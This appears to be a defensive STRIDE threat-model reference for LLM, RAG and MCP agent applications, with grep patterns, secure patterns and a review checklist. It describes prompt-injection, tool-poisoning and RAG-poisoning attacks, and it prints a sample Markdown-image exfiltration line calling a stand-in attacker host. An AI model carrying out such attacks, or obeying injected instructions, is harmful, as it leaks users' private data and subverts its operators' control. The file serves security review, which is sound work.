---
id: "domains/ai-llm-mcp"
category: "domain"
title: "AI, LLM, RAG & Agentic / MCP Surfaces (STRIDE+)"
applies_to: ["openai", "@anthropic-ai/sdk", "ai", "langchain", "llamaindex", "@modelcontextprotocol/sdk", "fastmcp", "bedrock"]
stride_focus: ["Spoofing", "Tampering", "Repudiation", "Information Disclosure", "Denial of Service", "Elevation of Privilege"]
---

# AI, LLM, RAG & Agentic / MCP Overlay (STRIDE+)

## Entry Points & Attack Surface

- Direct user prompts, multi-turn conversation histories, uploaded documents/images/PDFs, RAG knowledge bases, web/email/ticket/PR content ingested into context (indirect prompt injection).
- Tool/function calling schemas, Model Context Protocol (MCP) servers & clients, code interpreters, SQL/HTTP/shell tools, and downstream rendering of LLM output (Markdown, HTML, Mermaid, SQL, emails).

## STRIDE Failure Modes

- **Spoofing:** Indirect prompt injection embedded in external data (web page, PDF, GitHub issue, email, RAG chunk) impersonating system/developer instructions to hijack agent behavior; unauthenticated or DNS-rebinding-vulnerable local/remote MCP servers (`0.0.0.0` without OAuth/token auth or `Origin` check).
- **Tampering:** Tool-call argument manipulation (attacker-controlled text steering an LLM to call `delete_user`, `transfer_funds`, `write_file`, or `run_sql` with crafted parameters); RAG corpus poisoning (untrusted users injecting malicious chunks retrieved for other users); tool-description poisoning ("rug pull" / hidden instructions in third-party MCP tool metadata).
- **Repudiation:** Missing immutable audit logs of tool invocations (who initiated the session, which tool ran, exact arguments, approval state, and result) making post-incident forensics impossible.
- **Information Disclosure:** System prompt and secret extraction via prompt injection; **data exfiltration via Markdown images/links** (`![x](https://attacker.com/?d=SECRET)`) rendered in chat UIs; cross-tenant RAG leakage (vector similarity search missing `tenant_id` / ACL metadata filter); leaking tool API keys or private records when an agent calls an attacker-reachable HTTP/email/webhook tool (the "lethal trifecta": private data access + untrusted content exposure + external egress/communication).
- **Denial of Service:** Unbounded context length, missing `max_tokens` / step-count limits on agent loops (`maxSteps`), or unauthenticated/unthrottled LLM endpoints causing severe token/API cost exhaustion (Denial of Wallet).
- **Elevation of Privilege:** **Excessive agency**—granting an LLM/MCP agent broad write/delete/shell/SQL/admin tools without least privilege, user-scoped credentials, or human-in-the-loop confirmation; executing LLM-generated SQL/code (`eval`, `exec`, `child_process`) directly without sandboxing; confused deputy where an agent executes tools using a privileged service account instead of the calling user's permissions.

## Dangerous Sinks & Grep Patterns

```text
system\s*:\s*`[^`]*\$\{|role:\s*['"]system['"]
tools\s*:|toolChoice|McpServer|FastMCP|@mcp\.tool
dangerouslySetInnerHTML|rehypeRaw|allowDangerousHtml
exec\(|spawn\(|subprocess\.|eval\(|sqlQuery
maxSteps|max_tokens|streamText|generateText|chat\.completions
vector|embedding|similaritySearch|pinecone|pgvector|qdrant
```

- **Untrusted content in `system` prompt**: Interpolating user/RAG text into the `system` role collapses instruction/data separation.
- **Markdown rendering with external image loading**: Enables zero-click exfiltration of sensitive context via crafted `![](https://...)` URLs.
- **Privileged tool without confirmation**: Any mutating/exfiltrating tool (`send_email`, `http_fetch`, `sql_write`, `shell`, `git_push`) reachable from untrusted input is a high-severity attack chain.

## Expected Secure Patterns

- Treat all LLM outputs and external RAG/tool results as **untrusted input**—validate tool arguments against strict schemas, enforce deterministic server-side authorization (never trust the LLM to enforce RBAC/tenant isolation), and require explicit human approval for state-changing or external-egress actions.
- Run tools with the calling user's least-privilege token/scope (never a global admin service key) and enforce `tenant_id` + document ACL filters inside the vector/RAG query itself.
- Render LLM Markdown safely with raw HTML disabled (`rehype-sanitize`) and strict CSP (`img-src 'self'` or proxy) to block Markdown-image exfiltration.
- Authenticate all MCP servers (OAuth/Bearer + `Origin` validation on SSE/Streamable HTTP), pin/review third-party MCP server definitions, and cap `max_tokens`, tool-call iterations (`maxSteps`), and per-user/tenant spend rates.

## Verification Checks

- [ ] Untrusted user/RAG/web data is never interpolated into system instructions without clear framing, and security controls are enforced in deterministic code—not prompt text.
- [ ] Every LLM/MCP tool enforces caller-scoped authz, strict argument schema validation, and least privilege (no raw shell/arbitrary SQL/unrestricted SSRF without sandboxing + approval).
- [ ] RAG / vector queries filter by authenticated `tenant_id` and document-level ACLs before returning chunks to the model.
- [ ] Chat/UI rendering sanitizes HTML and restricts external image/link rendering via CSP to prevent Markdown exfiltration.
- [ ] All LLM/agent endpoints enforce authentication, per-user/tenant rate/budget limits, `max_tokens`, and bounded tool-call loop steps.
